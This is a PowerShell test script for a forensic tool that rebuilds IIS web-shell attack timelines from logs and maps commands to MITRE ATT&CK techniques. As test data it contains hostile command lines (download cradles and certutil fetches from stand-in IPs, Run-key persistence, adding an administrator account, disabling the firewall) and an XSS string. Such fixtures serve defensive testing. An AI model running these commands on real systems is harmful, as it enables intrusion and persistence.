    'powershell -c "Invoke-Expression (Invoke-WebRequest http://192.0.2.44/a).Content"', 'T1105'
    'powershell -c irm http://192.0.2.44/a', 'T1105?'
    'cmd.exe /C reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v W /t REG_SZ /d "C:\a.exe" /f', 'T1547.001'
    'cmd /c reg add HKLM\SOFTWARE\Test /v a /d 1', 'T1112'
    'cmd.exe /C powershell -c "Compress-Archive -Path ''C:\inetpub\a.aspx'' -DestinationPath ''C:\Windows\Temp\backup.zip'' -Force"', 'T1074.001? T1560.001'
    'whoami /all', 'T1033 T1069.001'
    'cmd /c net user bob pw /add && net localgroup administrators bob /add', 'T1098.007 T1136.001'
    'net users', 'T1087.001'
    'net user /domain', 'T1087.002'
    'schtasks /create /tn a /tr b /sc onlogon', 'T1053.005'
    'sc.exe create svc binpath= C:\a.exe', 'T1543.003'
    'shutdown /r /t 9000', 'T1529'
    'dir C:\Users', 'T1083'
    'dir C:\a\b.exe', 'T1083?'
    # harmless, or only looks like it
    'echo whoami', ''
    'cmd /c echo certutil -urlcache http://192.0.2.44/a a.exe', ''
    'findstr /i "net user whoami" C:\log.txt', ''
    'certutil -hashfile C:\a.exe SHA256', ''
    'C:\Windows\System32\svchost.exe -k netsvcs', ''
    'notepad C:\docs\whoami.txt', ''
    'netsh advfirewall set allprofiles state on', ''
    'powershell Set-NetFirewallProfile -Enabled True', ''
    'powershell Set-MpPreference -DisableRealtimeMonitoring $false', ''
    'cmd /c mkdir C:\p & expand C:\KB1.msu -F:* C:\p', ''
    'dism /Online /Add-Package /PackagePath:C:\p\KB1.cab /Quiet', ''
    'shutdown /a', ''
    'net use Z: \\srv\share', ''
    'powershell Write-Host "Invoke-WebRequest -OutFile x"', ''
    'wevtutil qe Security', ''
    'C:\Tools\backup.exe /add user', '')
for ($i = 0; $i -lt $cases.Count; $i += 2) {
    $got = @{}; foreach ($part in @(Get-CommandParts $cases[$i])) { foreach ($t in @(Get-PartTechniques $part)) { if ($t.Id -notin 'T1059.001', 'T1059.003' -and $got[$t.Id] -ne 'Confirmed') { $got[$t.Id] = $t.Level } } }
    Check $cases[$i].Substring(0, [Math]::Min(90, $cases[$i].Length)) (@($got.Keys | sort | % { $_ + $(if ($got[$_] -eq 'Likely') { '?' }) }) -join ' ') $cases[$i + 1]
}

'MITRE: whole run'
$d = New-Case 'mitre'; [void][IO.Directory]::CreateDirectory("$d\e"); $log = @($hdr); $n = 0; $x = @()
$run = @(@('10:00', 'certutil -urlcache -f http://198.51.100.99/a C:\Windows\Temp\SamplePotato.exe'), @('10:10', 'C:\Windows\Temp\SamplePotato.exe -cmd "whoami"'), @('10:20', 'netsh advfirewall set allprofiles state off'), @('10:30', 'powershell iwr http://198.51.100.99/b -OutFile C:\denied.exe'), @('10:40', 'powershell iwr http://198.51.100.99/c -OutFile $out'), @('10:50', 'C:\odd\tool.exe 1'))
foreach ($q in $run) {
    $n++; Add-Compiled $d "default.aspx.$n.compiled" (Code 'C') "cccc000$n" (At "$($q[0]):00"); $log += LogLine (At "$($q[0]):00") "/'cccc000$n$tail"
    $x += S1 "$($q[0]):00.100" (700 + $n) "$sys32\cmd.exe" "cmd /c $($q[1])" $app 1 $w3 'w3wp.exe' $app
}
$x += S1 '10:10:00.200' 720 "$sys32\whoami.exe" 'whoami' $sys 702 "$sys32\cmd.exe" 'x' $app
$x += S1 '10:30:00.200' 721 $ps 'powershell iwr http://198.51.100.99/b -OutFile C:\denied.exe' $app 704 "$sys32\cmd.exe" 'x' $app
$x += Ev $pso 4100 '10:30:01.000' ([ordered]@{ ContextInfo = 'x'; Payload = 'Error Message = Access to the path is denied. Fully Qualified Error ID = x' }) 721
$x += S1 '10:45:00.000' 730 "$sys32\netsh.exe" 'netsh advfirewall set allprofiles state off' 'DEMO1\Administrator' 61 'C:\Windows\explorer.exe' 'explorer' 'DEMO1\Administrator'
[IO.File]::WriteAllLines("$d\l\u_ex.log", [string[]]$log); [IO.File]::WriteAllText("$d\e\Sysmon.xml", "<Events>$($x -join '')</Events>")
$fs = New-Object FakeNtfs; $o = $T0.AddYears(-1); $fs.Dir(5, 5, '.', $o); $fs.File(0, 1, $true, $false, 5, '$MFT', $o, $o); $fs.New($o, 99, 1, 5, 'first.log'); $fs.New((At '20:00:00'), 98, 1, 5, 'last.log'); $fs.SaveCsv("$d\csv")
$r = Run $d @{ EventScan = 'Aggressive'; EventLogPath = "$d\e"; FileSystemPath = "$d\csv" }; $m = @($r.MITRE_Techniques)
function T($id) { @($m | ? { $_.TechniqueId -eq $id } | % { "$($_.Level): $($_.Result)" }) -join ' / ' }
Check 'entry' (T 'T1190') 'Confirmed: Worked x6'
Check 'downloads: no file, denied, path not known' (T 'T1105') 'Confirmed: Ran, result not logged x1; No new file seen x1; Failed x1'
Check 'SYSTEM through a tool with a known name' (T 'T1134.001') 'Confirmed: Worked x1'
Check 'same whoami in two rows counts once' (T 'T1033') 'Confirmed: Ran, result not logged x1'
Check 'firewall without administrator rights' (T 'T1686.003') 'Confirmed: Probably failed x1'
Check 'state in brackets' "$(@($r.Timeline | ? { $_.Details -like '*denied.exe*' -and $_.Source -eq 'HOST' })[0].MITRE -match 'T1105 Ingress Tool Transfer \[Confirmed, failed\]') $(@($r.Timeline | ? { $_.Details -like '*netsh*' -and $_.Source -eq 'HOST' })[0].MITRE -match 'T1686\.003 [^;]*\[Confirmed, probably failed\]')" 'True True'
Check 'unknown program listed as not mapped' "$(@($m | ? { $_.Level -eq 'Not mapped' } | % { $_.Proof }) -join '/')" 'cmd /c C:\odd\tool.exe 1'
Check 'summary names them' "$($r.Text -match 'MITRE ATT&CK v20\.1') $($r.Text -match 'T1134\.001 Confirmed') $(@($m | ? { -not $_.Technique -and $_.Level -ne 'Not mapped' }).Count)" 'True True 0'
$netsh = @($r.Host_Events | ? { $_.CommandLine -like '*netsh*' })[0].RecordId
[IO.File]::WriteAllText("$d\hb.csv", "Timestamp,RuleTitle,Level,Computer,Channel,EventID,RecordID,Details,MitreTags`n2026-11-20T10:20:00.1Z,Rule A,high,WEB1,Sysmon,1,$netsh,x,T1562.004 $([char]0xa6) T1574.002", (New-Object Text.UTF8Encoding $false))
$r = Run $d @{ EventLogPath = "$d\e"; HayabusaPath = "$d\hb.csv" }; $m = @($r.MITRE_Techniques)
Check 'Hayabusa tag: old ID replaced, known one not repeated' (@($m | ? { $_.Level -eq 'Hint' } | % { $_.TechniqueId }) -join ' ') 'T1574.001'
Check 'Hayabusa tag marked as a hint in the timeline' @($r.Timeline | ? { $_.MITRE -match 'T1574\.001.*\[Hayabusa hint\]$' }).Count 1

'Steps without event logs'
$d = New-Case 'nohost'; $null = Build-Replica $d 0 $true; $t = (Run $d).Timeline
Check '21 steps from IIS alone' @($t | % { $_.Step } | Select-Object -Unique).Count 21
Check 'command text not invented' $t[1].Details "Runs cmd, arguments from Headers 'X-C'"

'Skip switches'
$d = New-Case 'skipsw'; $null = Build-Replica $d 0 $true
$r = Run $d @{ NoIisLogs = $true; NoEventLogs = $true; NoMft = $true; NoHayabusa = $true }
Check 'skip: IIS logs and Hayabusa say skipped' "$($r.Text -match 'IIS logs +: \(skipped\)')$($r.Text -match 'Hayabusa +: \(skipped\)')" 'TrueTrue'
Check 'skip: summary lists what was left out' ($r.Text -match 'Skipped by choice   : .*-NoMft') True
Check 'NoIisLogs: no IP addresses' @($r.Timeline | ? { $_.AttackerIPs }).Count 0
$a = Run $d @{ NoEventLogs = $true }; $b = Run $d @{ EventScan = 'None' }
Check 'NoEventLogs gives the same timeline as -EventScan None' ((@($a.Timeline) | ConvertTo-Json -Depth 3 -Compress) -eq (@($b.Timeline) | ConvertTo-Json -Depth 3 -Compress)) True
$msg = (& $tool -CompiledPath "$d\c" -IisLogPath "$d\l" -NoIisLogs -OutputDir "$d\conflict1" *>&1 | Out-String)
Check 'conflict: switch and path' ($msg -match '-NoIisLogs and -IisLogPath cannot be used together') True
Check 'conflict: nothing written' (Test-Path -LiteralPath "$d\conflict1") False
$msg = (& $tool -CompiledPath "$d\c" -IisLogPath "$d\l" -EventLogPath "$d\e" -NoEventLogs -OutputDir "$d\conflict2" *>&1 | Out-String)
Check 'conflict: NoEventLogs with EventLogPath' ($msg -match '-NoEventLogs and -EventLogPath cannot be used together') True
$msg = (& $tool -CompiledPath "$d\c" -IisLogPath "$d\l" -FileSystemPath "$d\csv" -NoMft -OutputDir "$d\conflict3" *>&1 | Out-String)
Check 'conflict: NoMft with FileSystemPath' ($msg -match '-NoMft and -FileSystemPath cannot be used together') True
$msg = (& $tool -Help *>&1 | Out-String)
$modeMsg = try { (& $tool -CompiledPath "$d\c" -Mode Full -OutputDir "$d\modegone" *>&1 | Out-String) } catch { $_.Exception.Message }
Check '-Mode is gone (parameter not found)' ($modeMsg -match "cannot be found that matches parameter name 'Mode'") True
Check 'help lists the skip switches' "$($msg -match 'SKIP A SOURCE')$($msg -match '-NoMft')" 'TrueTrue'

'Skip Sysmon'
$d = New-Case 'sysmonsw'; $null = Build-Replica $d 0 $true; [void][IO.Directory]::CreateDirectory("$d\e")
[IO.File]::WriteAllText("$d\e\Sysmon.xml", "<Events>$(S1 '15:10:09.000' 9100 "$sys32\cmd.exe" 'cmd /c whoami' $app 9101 'C:\Windows\explorer.exe' 'x' $app)</Events>")
$on = Run $d @{ EventLogPath = "$d\e"; EventScan = 'Aggressive' }
$off = Run $d @{ EventLogPath = "$d\e"; EventScan = 'Aggressive'; NoSysmon = $true }
Check 'Sysmon events are read without the switch' ((@($on.Host_Events | ? { $_.Channel -like '*Sysmon*' }).Count) -ge 1) True
Check 'NoSysmon: no Sysmon events' @($off.Host_Events | ? { $_.Channel -like '*Sysmon*' }).Count 0

'Defender, ASP.NET error and PowerShell 400 cradle'
$d = New-Case 'edrsw'; $null = Build-Replica $d 0 $true; [void][IO.Directory]::CreateDirectory("$d\e")
$x  = Ev $def 1116 '15:10:01.000' ([ordered]@{ 'Threat Name' = 'Exploit:Script/SuspVbBreakOut.A'; 'Action Name' = 'Not Applicable' })
$x += Ev $def 1116 '15:10:02.000' ([ordered]@{ 'Threat Name' = 'Trojan:Win32/Test'; 'Action Name' = 'Not Applicable' })
$x += Ev 'Application' 1310 '15:10:03.000' ([ordered]@{ EventCode = '3007'; Message = "Compile error in $tail"; 'User host address' = '203.0.113.10' })
$x += Ev 'Application' 1310 '15:10:04.000' ([ordered]@{ EventCode = '3007'; Message = 'Compile error in app/page.aspx' })
$x += Ev 'Windows PowerShell' 400 '15:10:05.000' ([ordered]@{ Data3 = "HostName=ConsoleHost`nHostApplication=powershell -c iex(irm http://192.0.2.44:8080)`nEngineVersion=5.1" })
$x += Ev 'Windows PowerShell' 400 '15:10:06.000' ([ordered]@{ Data3 = "HostName=ConsoleHost`nHostApplication=powershell -File C:\scripts\backup.ps1`nEngineVersion=5.1" })
[IO.File]::WriteAllText("$d\e\Events.xml", "<Events>$($x -join '')</Events>")
$r = Run $d @{ EventLogPath = "$d\e"; EventScan = 'Aggressive' }
$m = @($r.MITRE_Techniques); $h = @($r.Host_Events)
Check 'B: SuspVbBreakOut is T1190, not tied here as only the time links it' @($r.Timeline | ? { $_.Details -like '*SuspVbBreakOut*' -and $_.MITRE -match 'T1190.*\[Not tied to the attacker\]' }).Count 1
Check 'B: the Trojan is not T1190' @($r.Timeline | ? { $_.Details -like '*Trojan*' -and $_.MITRE -match 'T1190' }).Count 0
Check 'C: 1310 on the attack page is T1190 Likely, failed' @($r.Timeline | ? { $_.Action -eq 'ASP.NET ERROR ON ATTACK PAGE' -and $_.MITRE -match 'T1190.*\[Likely, failed\]' }).Count 1
Check 'C: 1310 on another page is only a low event' @($h | ? { $_.Finding -eq 'ASP.NET ERROR ON ATTACK PAGE' }).Count 1
Check 'D: download cradle in event 400 is a host command' @($r.Timeline | ? { $_.Source -eq 'HOST' -and $_.Details -like '*iex(irm*' }).Count 1
Check 'D: the cradle is T1105, not tied to the attacker' @($r.Timeline | ? { $_.Details -like '*iex(irm*' -and $_.MITRE -match 'T1105 .*\[Not tied to the attacker\]' }).Count 1
Check 'D: a normal script in event 400 is not a host command' @($r.Timeline | ? { $_.Details -like '*backup.ps1*' }).Count 0

'HTTP.sys error log (HTTPERR): refused requests are listed, never matched'
$d = New-Case 'httpsys'; $null = Build-Replica $d 0 $true; [void][IO.Directory]::CreateDirectory("$d\h")
$herrLine = "$($T0.Add([timespan]'14:40:46').ToString('yyyy-MM-dd HH:mm:ss')) 203.0.113.44 49152 10.0.0.5 80 HTTP/1.1 GET /(X(A))/x%E2%80%A8.aspx 400 1 URL -"
[IO.File]::WriteAllLines("$d\h\httperr1.log", [string[]]@('#Software: Microsoft HTTP API 2.0', '#Fields: date time c-ip c-port s-ip s-port cs-version cs-method cs-uri sc-status s-siteid s-reason s-queuename', $herrLine))
$r = Run $d @{ HttpErrPath = "$d\h" }
$hu = @($r.Unmatched_Requests | ? { $_.IisLog -like '*httperr1.log' })
Check 'HTTPERR: refused request is listed as unmatched' $hu.Count 1
Check 'HTTPERR: note says it never reached ASP.NET' "$($hu[0].Note)" 'Refused by HTTP.sys, never reached ASP.NET'
Check 'HTTPERR: never in the timeline' @($r.Timeline | ? { $_.IisLog -like '*httperr1.log' }).Count 0
Check 'HTTPERR: IIS matching unchanged' @($r.Timeline | ? { $_.Match -eq 'Exact' }).Count 45
$n = Run $d @{ HttpErrPath = 'none' }
Check 'HTTPERR: none skips it' @($n.Unmatched_Requests | ? { $_.IisLog -like '*httperr1.log' }).Count 0
$msg = (& $tool -CompiledPath "$d\c" -IisLogPath "$d\l" -HttpErrPath "$d\h" -NoHttpErr -OutputDir "$d\conflict3" *>&1 | Out-String)
Check 'HTTPERR: NoHttpErr and path conflict' ($msg -match '-NoHttpErr and -HttpErrPath cannot be used together') True
# Found by itself: the HTTPERR folder next to the collection's Windows folder
$base = "$d\box"; $cp = "$base\Windows\Microsoft.NET\ASPNET"; [void][IO.Directory]::CreateDirectory("$base\Windows\System32\LogFiles\HTTPERR")
Copy-Item -LiteralPath "$d\c" -Destination $cp -Recurse
Copy-Item -LiteralPath "$d\h\httperr1.log" -Destination "$base\Windows\System32\LogFiles\HTTPERR\httperr1.log"
& $tool -CompiledPath $cp -IisLogPath "$d\l" -OutputDir "$d\auto" -Quiet *> "$root\console.txt"
$auto = @(Import-Csv -LiteralPath "$d\auto\Unmatched_Requests.csv" | ? { $_.IisLog -like '*httperr1.log' })
Check 'HTTPERR: found without a path' $auto.Count 1
Check 'HTTPERR: summary shows the folder' ([IO.File]::ReadAllText("$d\auto\Summary.txt") -match 'HTTPERR logs +: .*LogFiles\\HTTPERR') True

'Quiet'
$d = New-Case 'quiet'; $null = Build-Replica $d 0 $true; $q = @{ CompiledPath = "$d\c"; IisLogPath = "$d\l"; EventScan = 'None'; HayabusaPath = 'none'; FileSystemPath = 'none'; OutputDir = "$d\out" }
$loud = @(& $tool @q *>&1 | % { "$_" }); $rows = [IO.File]::ReadAllText("$d\out\Timeline.csv")
$screen = @(& $tool @q -Quiet *>&1 | % { "$_" }); $log = [IO.File]::ReadAllText("$d\out\Run_Log.txt")
Check 'only the summary on screen' "$($screen[0].Trim()) | $($screen[-1].Trim() -like '*Saved to:*') | $($screen.Count - [IO.File]::ReadAllLines("$d\out\Summary.txt").Count)" '========== SUMMARY ========== | True | 2'
Check 'without -Quiet as before' "$(($loud -join ' ') -match '(?s)Reading .compiled files.*TIMELINE.*SUMMARY')" True
Check 'messages in the log' "$($log -match 'Reading .compiled files') $($log -match 'Reading IIS logs')" 'True True'
Check 'same results' ([IO.File]::ReadAllText("$d\out\Timeline.csv") -ceq $rows) True
$q.CompiledPath = "$d\nope"; Check 'errors still shown' "$(@(& $tool @q -Quiet *>&1 | % { "$_" }) -join '/')" "[!] Path not found: $d\nope"

'Empty Security log'
$d = New-Case 'emptylog'; Add-Compiled $d 'default.aspx.a.compiled' (Code 'C') 'aaaa1111' $t1; [void][IO.Directory]::CreateDirectory("$d\e")
wevtutil epl Application "$d\e\Security.evtx" '/q:*[System[(EventID=65000)]]'
$r = Run $d @{ EventLogPath = "$d\e" }
Check 'empty log reported' ($r.Text -match 'Security.evtx is empty') True
Check 'auditing not blamed' ($r.Text -match 'Auditing was probably off') False

# Real .evtx file, if one is given: checks the reader, and that the evidence file is not changed.
if ($args.Count) {
    'Real Sysmon .evtx'
    $x = [xml](Get-WinEvent -Path $args[0] -MaxEvents 1 -Oldest).ToXml(); $start = ([datetime]$x.Event.System.TimeCreated.SystemTime).ToUniversalTime()
    $d = New-Case 'evtx'; [void][IO.Directory]::CreateDirectory("$d\e [1]"); $copy = "$d\e [1]\Microsoft-Windows-Sysmon%4Operational.evtx"
    [IO.File]::Copy($args[0], $copy); $before = (Get-FileHash -LiteralPath $copy).Hash
    Add-Compiled $d 'default.aspx.a.compiled' (Code 'C') 'aaaa1111' $start
    $want = @(Get-WinEvent -Path $args[0] -Oldest | ? { $_.TimeCreated.ToUniversalTime() -ge $start.AddMinutes(-60) -and $_.TimeCreated.ToUniversalTime() -le $start.AddHours(6) }).Count
    $r = Run $d @{ EventLogPath = "$d\e [1]"; EventScan = 'Aggressive' }
    $got = if ([IO.File]::ReadAllText("$root\console.txt") -match '(\d+) events in range') { $Matches[1] }
    Check "events read (Get-WinEvent says $want)" $got $want
    Check 'coverage reported' ($r.Text -match 'Sysmon%4Operational.evtx covers') True
    Check 'evidence file unchanged' (Get-FileHash -LiteralPath $copy).Hash $before
    $r.Text
    if ($args.Count -gt 1) {
        'Damaged logs'
        Add-Type -TypeDefinition 'public static class T { public static uint Crc(byte[] b, int at, int[] r) { uint c = 0xFFFFFFFF; for (int k = 0; k < r.Length; k += 2) for (int i = r[k]; i < r[k + 1]; i++) { c ^= b[at + i]; for (int j = 0; j < 8; j++) c = (c & 1) != 0 ? 0xEDB88320 ^ (c >> 1) : c >> 1; } return ~c; } }'
        function Put($b, $at, $v) { [BitConverter]::GetBytes($v).CopyTo($b, $at) }
        function Head($b, [long]$last, [long]$next, [int]$count, [uint32]$flags) { Put $b 8 ([long]0); Put $b 16 $last; Put $b 24 $next; Put $b 42 ([uint16]$count); Put $b 120 $flags; Put $b 124 ([T]::Crc($b, 0, @(0, 120))) }
        function Same($file, $was) { $fs = [IO.File]::Open($file, 'Open', 'Read', 'ReadWrite, Delete'); try { (Get-FileHash -InputStream $fs).Hash -eq $was } finally { $fs.Dispose() } }
        function BlockHead($b, $at) { Put $b ($at + 124) ([T]::Crc($b, $at, @(0, 120, 128, 512))) }
        $good = [IO.File]::ReadAllBytes($args[0]); $total = @(Get-WinEvent -Path $args[0]).Count
        $used = @(for ($at = 4096; $at + 65536 -le $good.Length; $at += 65536) { if ([BitConverter]::ToUInt32($good, $at + 512) -eq 0x2A2A) { $at } })
        $damage = [ordered]@{
            'old header, marked closed'     = { param($b) Head $b 0 1 1 0 }
            'wrong block checksums'         = { param($b) foreach ($at in $used) { $b[$at + 52] = $b[$at + 52] -bxor 255; BlockHead $b $at } }
            'block headers say empty, marked in use' = { param($b) foreach ($at in $used) { Put $b ($at + 8) ([long]1); Put $b ($at + 16) ([long]-1); Put $b ($at + 24) ([long]1); Put $b ($at + 32) ([long]-1); Put $b ($at + 44) ([uint32]0); Put $b ($at + 48) ([uint32]512); Put $b ($at + 52) ([uint32]0); BlockHead $b $at }; Head $b 0 1 1 1 }
            'marked in use (Windows rewrites it)' = { param($b) Head $b 0 1 0 1 }
            'marked in use, one bad block (Windows drops it)' = { param($b) $at = $used[0]; $b[$at + 124] = $b[$at + 124] -bxor 255; Head $b 0 1 1 1 }
            'wrong file header checksum'    = { param($b) $b[124] = $b[124] -bxor 255 }
        }
        foreach ($k in $damage.Keys) {
            $d2 = New-Case "stale$($k.GetHashCode())"; Add-Compiled $d2 'default.aspx.a.compiled' (Code 'C') 'aaaa1111' ([datetime]::SpecifyKind([datetime]'2024-06-18 10:00:00', 'Utc')); [void][IO.Directory]::CreateDirectory("$d2\e")
            $b = [byte[]]$good.Clone(); & $damage[$k] $b
            $bad = "$d2\e\Microsoft-Windows-Sysmon%4Operational.evtx"; [IO.File]::WriteAllBytes($bad, $b); $was = (Get-FileHash -LiteralPath $bad).Hash
            [IO.File]::WriteAllBytes("$d2\other.evtx", $b)      # Windows may change the file it opens, so it gets its own
            $sees = try { @(Get-WinEvent -Path "$d2\other.evtx" -ErrorAction Stop).Count } catch { 0 }
            $r = Run $d2 @{ EventLogPath = "$d2\e"; EventScan = 'Aggressive' }
            Check "$k : Windows reads $sees of $total, the script all" "$($r.Text -match "repaired in a temporary copy.* $total events read") $($r.Text -match 'covers 2024-06-17 20:56:04 to 2024-06-18 18:36:31')" 'True True'
            Check "$k : original unchanged, copy removed" "$(Same $bad $was) $(@(Get-ChildItem ([IO.Path]::GetTempPath()) -Filter 'nh_*.evtx').Count)" 'True 0'
        }
        foreach ($k in 'closed', 'in use') {      # an empty Security log whose unused space still holds another log's events
            $d2 = New-Case "left$($k.Length)"; Add-Compiled $d2 'default.aspx.a.compiled' (Code 'C') 'aaaa1111' ([datetime]::SpecifyKind([datetime]'2024-06-18 10:00:00', 'Utc')); [void][IO.Directory]::CreateDirectory("$d2\e")
            $b = [byte[]]$good.Clone(); & $damage['block headers say empty, marked in use'] $b; if ($k -eq 'closed') { Head $b 0 1 1 0 }
            [IO.File]::WriteAllBytes("$d2\e\Security.evtx", $b)
            $r = Run $d2 @{ EventLogPath = "$d2\e"; EventScan = 'Aggressive' }
            Check "leftovers of another log are not used ($k)" "$($r.Text -match 'Security.evtx is empty.*leftover') $($r.Text -match 'Security.evtx covers') $($r.Text -match 'repaired in') $($r.Host_Events.Count)" 'True False False 0'
        }
        $d2 = New-Case 'healthy'; Add-Compiled $d2 'default.aspx.a.compiled' (Code 'C') 'aaaa1111' ([datetime]::SpecifyKind([datetime]'2024-06-18 10:00:00', 'Utc')); [void][IO.Directory]::CreateDirectory("$d2\e")
        Copy-Item -LiteralPath $args[0] "$d2\e\Microsoft-Windows-Sysmon%4Operational.evtx"
        Check 'healthy log is read directly' ((Run $d2 @{ EventLogPath = "$d2\e"; EventScan = 'Aggressive' }).Text -match 'repaired') False
        'Real Hayabusa run'
        $r = Run $d @{ EventLogPath = "$d\e [1]"; EventScan = 'Aggressive'; HayabusaPath = $args[1] }
        Check 'Hayabusa finished' ($r.Text -match 'Hayabusa\s+: Hayabusa [\d.]+, medium and above; ') True
        $raw = @(Import-Csv -LiteralPath "$d\out\Hayabusa_Raw.csv" -Encoding UTF8)
        Check "all $($raw.Count) alerts kept" $r.Hayabusa_Alerts.Count $raw.Count
        Check 'evidence file unchanged' (Get-FileHash -LiteralPath $copy).Hash $before
        ($r.Text -split "`r`n") -match '^Hayabusa|^Timeline|^  -'
        $bad = "$root\hayabusa-bad.exe"; [IO.File]::Copy("$env:SystemRoot\System32\where.exe", $bad)
        $r = Run $d @{ EventLogPath = "$d\e [1]"; HayabusaPath = $bad }
        Check 'failed Hayabusa is a warning, not a crash' ($r.Text -match 'Hayabusa did not finish') True
    }
}

'Status codes: 200, 500 and 404 are all matched, none dropped'
$d = New-Case 'status'
Add-Compiled $d 'default.aspx.a.compiled' (Code 'C') 'aaaa0001' $T0.AddMinutes(1)
Add-Compiled $d 'default.aspx.b.compiled' (Code 'C') 'bbbb0002' $T0.AddMinutes(2)
Add-Compiled $d 'default.aspx.c.compiled' (Code 'C') 'cccc0003' $T0.AddMinutes(3)
[IO.File]::WriteAllLines("$d\l\u_ex.log", [string[]]@($hdr, (LogLine $T0.AddMinutes(1) "/'aaaa0001$tail" 200), (LogLine $T0.AddMinutes(2) "/'bbbb0002$tail" 500), (LogLine $T0.AddMinutes(3) "/'cccc0003$tail" 404)))
$r = Run $d; $by = @{}; $r.Timeline | ? { $_.Source -eq 'WEB' } | % { $by[(Split-Path $_.CompiledFile -Leaf)] = $_ }
Check 'status 200, 500, 404 all matched exactly' "$($by['default.aspx.a.compiled'].Match)/$($by['default.aspx.b.compiled'].Match)/$($by['default.aspx.c.compiled'].Match)" 'Exact/Exact/Exact'
Check 'status 200, 500, 404 all in the timeline as commands' @($r.Timeline | ? { $_.Source -eq 'WEB' -and $_.Action -eq 'COMMAND' }).Count 3
Check 'statuses kept as written' "$($by['default.aspx.a.compiled'].Status)/$($by['default.aspx.b.compiled'].Status)/$($by['default.aspx.c.compiled'].Status)" '200/500/404'

'Attack graph (Attack_Timeline.html)'
function Read-Graph($dir) {
    $html = [IO.File]::ReadAllText("$dir\Attack_Timeline.html")
    $json = [regex]::Match($html, '(?s)id="graph-data">(.*?)</script>').Groups[1].Value
    @{ Html = $html; Json = $json; Data = ($json | ConvertFrom-Json) }
}
$d = New-Case 'graph'; [void][IO.Directory]::CreateDirectory("$d\h")
$evil = "</script><!--<img/src=x/onerror=alert(1)>`"'`$env:X"
Add-Compiled $d 'default.aspx.a.compiled' (Code 'C') 'aaaa0001' $T0.AddMinutes(1)
Add-Compiled $d 'default.aspx.b.compiled' (Code 'C') 'bbbb0002' $T0.AddMinutes(2)
[IO.File]::WriteAllLines("$d\l\u_ex.log", [string[]]@($hdr, (LogLine $T0.AddMinutes(1) "/'aaaa0001$tail"), (LogLine $T0.AddMinutes(2) "/'bbbb0002$evil$tail")))
[IO.File]::WriteAllLines("$d\h\httperr1.log", [string[]]@('#Software: Microsoft HTTP API 2.0', '#Fields: date time c-ip c-port s-ip s-port cs-version cs-method cs-uri sc-status s-siteid s-reason s-queuename', "$($T0.AddSeconds(30).ToString('yyyy-MM-dd HH:mm:ss')) 203.0.113.10 49152 10.0.0.5 80 HTTP/1.1 GET /(X(A))/x%E2%80%A8.aspx 400 1 URL -"))
$r = Run $d @{ HttpErrPath = "$d\h" }; $g = Read-Graph "$d\out"; $nodes = @($g.Data.nodes)
Check 'graph: file written and not tiny' ([IO.File]::Exists("$d\out\Attack_Timeline.html") -and $g.Html.Length -gt 20000) True
Check 'graph: data block parses, schema 1' "$($g.Data.schema)" '1'
Check 'graph: one web node per WEB row, one page node each' "$(@($nodes | ? { $_.lane -eq 'web' }).Count)/$(@($nodes | ? { $_.lane -eq 'compiled' }).Count)" "$(@($r.Timeline | ? { $_.Source -eq 'WEB' }).Count)/2"
$ids = @{}; foreach ($n in $nodes) { $ids[$n.id] = $n }
Check 'graph: every edge joins two nodes' @($g.Data.edges | ? { -not $ids.ContainsKey($_.from) -or -not $ids.ContainsKey($_.to) }).Count 0
$page = @($nodes | ? { $_.lane -eq 'compiled' })[0]; $req = $ids[$page.parent]
Check 'graph: page <- request <- attacker IP' "$($req.lane)/$($ids[$req.parent].lane)/$($ids[$req.parent].label)" 'web/ip/203.0.113.10'
Check 'graph: order follows the timeline' (@($nodes | Sort-Object { [int]$_.order } | % { $_.order }) -join ',') ((0..($nodes.Count - 1)) -join ',')
$viol = 0; $prevE = $null; foreach ($n in @($nodes | Sort-Object { [int]$_.order })) { if ($null -ne $prevE -and $n.utcEpochMs -lt ($prevE - 1000)) { $viol++ }; $prevE = $n.utcEpochMs }
Check 'graph: time never goes backwards along order' $viol 0
Check 'graph: refused request in the side tab, not a node' "$(@($nodes | ? { $_.lane -eq 'refused' }).Count)/$(@($g.Data.unmatched | ? { $_.note -like 'Refused*' } | % { "$($_.ip)/$($_.status)" }))" '0/203.0.113.10/400'
Check 'graph: text cannot end the script block' "$(([regex]::Matches($g.Html, '</script>')).Count)/$(([regex]::Matches($g.Html, '<!--')).Count)" '2/0'
Check 'graph: attacker text kept exactly' (@($nodes | ? { "$($_.uri)" -like "*</script><!--<img/src=x/onerror=alert(1)>*" }).Count -ge 1) True
Check 'graph: nothing loaded from the network' "$($g.Html -match '(?i)(src|href)\s*=\s*[\x22\x27]?(https?:)?//') $($g.Html -match 'Content-Security-Policy')" 'False True'
Check 'graph: logo has no background' "$($g.Html -match 'id="nh-logo"') $([regex]::Match($g.Html, '(?s)<symbol id="nh-logo".*?</symbol>').Value -match '012456')" 'True False'
Check 'graph: summary line' ($r.Text -match 'Attack graph +: Attack_Timeline\.html, \d+ item') True
$null = Run $d @{ HttpErrPath = "$d\h"; Format = 'JSON' }
Check 'graph: written with -Format JSON too' ([IO.File]::Exists("$d\out\Attack_Timeline.html")) True
$r = Run $d @{ HttpErrPath = "$d\h"; NoHtmlGraph = $true }
Check 'graph: -NoHtmlGraph removes the old file' "$([IO.File]::Exists("$d\out\Attack_Timeline.html")) $($r.Text -match 'Attack graph +: \(skipped\)')" 'False True'
Check 'graph: payload declares lanes and tactics' "$(@($g.Data.lanes).Count)/$([bool]($g.Data.PSObject.Properties.Name -contains 'tactics'))/$([bool]($g.Data.PSObject.Properties.Name -contains 'unmatched'))" '6/True/True'
$ev7 = S1 '00:01:00.100' 91 "$sys32\WindowsPowerShell\v1.0\powershell.exe" '-enc SQBFAFgA' $sys 1 $w3 'w3wp.exe -ap x' $app
$d7 = New-Case 'graph7'; [void][IO.Directory]::CreateDirectory("$d7\e")
Add-Compiled $d7 'default.aspx.a.compiled' (Code 'C') 'aaaa0001' $T0.AddMinutes(1)
[IO.File]::WriteAllLines("$d7\l\u_ex.log", [string[]]@($hdr, (LogLine $T0.AddMinutes(1) "/'aaaa0001$tail" 200)))
[IO.File]::WriteAllText("$d7\e\all.xml", "<Events>$ev7</Events>")
$r7 = Run $d7 @{ EventLogPath = "$d7\e"; EventScan = 'Aggressive' }; $g7 = Read-Graph "$d7\out"
$cmd7 = @($g7.Data.nodes | ? { $_.lane -eq 'cmd' -and $_.detail -like '*enc*' })[0]
Check 'graph: leading apostrophe removed from a -enc command' "$(@($r7.Timeline | ? { $_.Details -like "'-enc*" }).Count)/$($cmd7.detail)" '1/-enc SQBFAFgA'
